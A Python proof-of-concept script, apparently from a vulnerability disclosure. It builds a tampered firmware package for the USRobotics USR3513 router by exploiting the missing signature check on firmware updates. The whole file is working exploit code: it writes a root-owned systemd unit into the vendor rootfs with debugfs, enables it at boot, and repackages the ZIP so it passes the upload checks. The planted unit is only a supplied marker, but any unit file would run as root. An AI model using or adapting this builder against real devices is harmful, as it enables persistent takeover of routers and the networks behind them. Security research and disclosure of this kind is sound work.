#!/usr/bin/env python3
"""Build the attacker-crafted firmware package for USRobotics USR3513 (FW 0153).

The vendor update path (/www/pages/cgi-bin/upload.py -> /etc/custscripts/firmup_mon.sh
-> /etc/custscripts/writefw.sh) never verifies a signature or a hash, so a package that
differs from the vendor one only inside the ext3 rootfs image is installed as-is.

This script takes the genuine vendor ZIP, adds one systemd unit (+ its enable symlink)
to a scratch copy of image-lspeed-quark.ext3 with debugfs(8), and writes a new ZIP with
the same member names. bzImage, the initramfs, modules-quark.tgz and grub.conf are the
untouched vendor members (byte-identical after decompression).

usage: python3 -I build_poc_fw.py <vendor.zip> <marker.service> <work_dir> <out.zip>
"""
import hashlib
import os
import subprocess
import sys
import zipfile

vendor_zip, marker_unit, work, out_zip = sys.argv[1:5]
os.makedirs(work, exist_ok=True)
img = os.path.join(work, "poc-rootfs.ext3")

MEMBERS = ["boot/grub/grub.conf", "bzImage",
           "core-image-minimal-initramfs-quark.cpio.gz", "image-lspeed-quark.ext3",
           "modules-quark.tgz"]
UNIT = "b1507-poc-marker.service"
UNIT_PATH = "/lib/systemd/system/" + UNIT
WANTS = "/etc/systemd/system/multi-user.target.wants/" + UNIT


def debugfs(cmd, rw=False):
    args = ["debugfs"] + (["-w"] if rw else []) + ["-R", cmd, img]
    p = subprocess.run(args, stdout=subprocess.PIPE, stderr=subprocess.STDOUT, text=True)
    return p.returncode, p.stdout.strip()


with zipfile.ZipFile(vendor_zip) as z:
    # Scratch copy of the vendor rootfs image.
    with open(img, "wb") as fh:
        fh.write(z.read("image-lspeed-quark.ext3"))
    print("vendor image sha256 :", hashlib.sha256(open(img, "rb").read()).hexdigest())
    for cmd in ["stat " + UNIT_PATH, "stat " + WANTS]:
        rc, out = debugfs(cmd)
        print("before  %-90s -> rc=%d %s" % (cmd, rc, out.splitlines()[-1] if out else ""))

    # 1) plant the unit, 2) enable it exactly like the vendor units are enabled.
    for cmd in ["write %s %s" % (os.path.abspath(marker_unit), UNIT_PATH),
                "sif %s mode 0100644" % UNIT_PATH,
                "sif %s uid 0" % UNIT_PATH,
                "sif %s gid 0" % UNIT_PATH,
                "symlink %s /lib/systemd/system/%s" % (WANTS, UNIT),
                "sif %s mode 0120777" % WANTS]:
        rc, out = debugfs(cmd, rw=True)
        print("debugfs -w %-78s rc=%d" % (cmd, rc))
    for cmd in ["stat " + UNIT_PATH, "stat " + WANTS,
                "cat " + UNIT_PATH]:
        rc, out = debugfs(cmd)
        print("$ debugfs -R '%s'\n%s" % (cmd, out))

    # New package: same member names, only the ext3 image differs.
    with zipfile.ZipFile(out_zip, "w", compression=zipfile.ZIP_DEFLATED, compresslevel=6) as o:
        for name in MEMBERS:
            data = open(img, "rb").read() if name == "image-lspeed-quark.ext3" else z.read(name)
            zi = zipfile.ZipInfo(name, date_time=z.getinfo(name).date_time)
            zi.compress_type = zipfile.ZIP_DEFLATED
            zi.external_attr = z.getinfo(name).external_attr
            o.writestr(zi, data)
    src = z

print("\nmember            vendor_sha256 == poc_sha256   declared size (upload.py minimum)")
MIN = {"boot/grub/grub.conf": 512, "image-lspeed-quark.ext3": 83886080,
       "core-image-minimal-initramfs-quark.cpio.gz": 2097152, "modules-quark.tgz": 1048576,
       "bzImage": 2097152}
with zipfile.ZipFile(vendor_zip) as a, zipfile.ZipFile(out_zip) as b:
    for name in MEMBERS:
        ha = hashlib.sha256(a.read(name)).hexdigest()
        hb = hashlib.sha256(b.read(name)).hexdigest()
        print("%-44s %-5s %11d >= %-9d %s" % (name, str(ha == hb), b.getinfo(name).file_size,
                                             MIN[name], "ok" if b.getinfo(name).file_size >= MIN[name] else "FAIL"))
print("\npoc image sha256    :", hashlib.sha256(open(img, "rb").read()).hexdigest())
print("poc zip sha256      :", hashlib.sha256(open(out_zip, "rb").read()).hexdigest(),
      "size", os.path.getsize(out_zip))
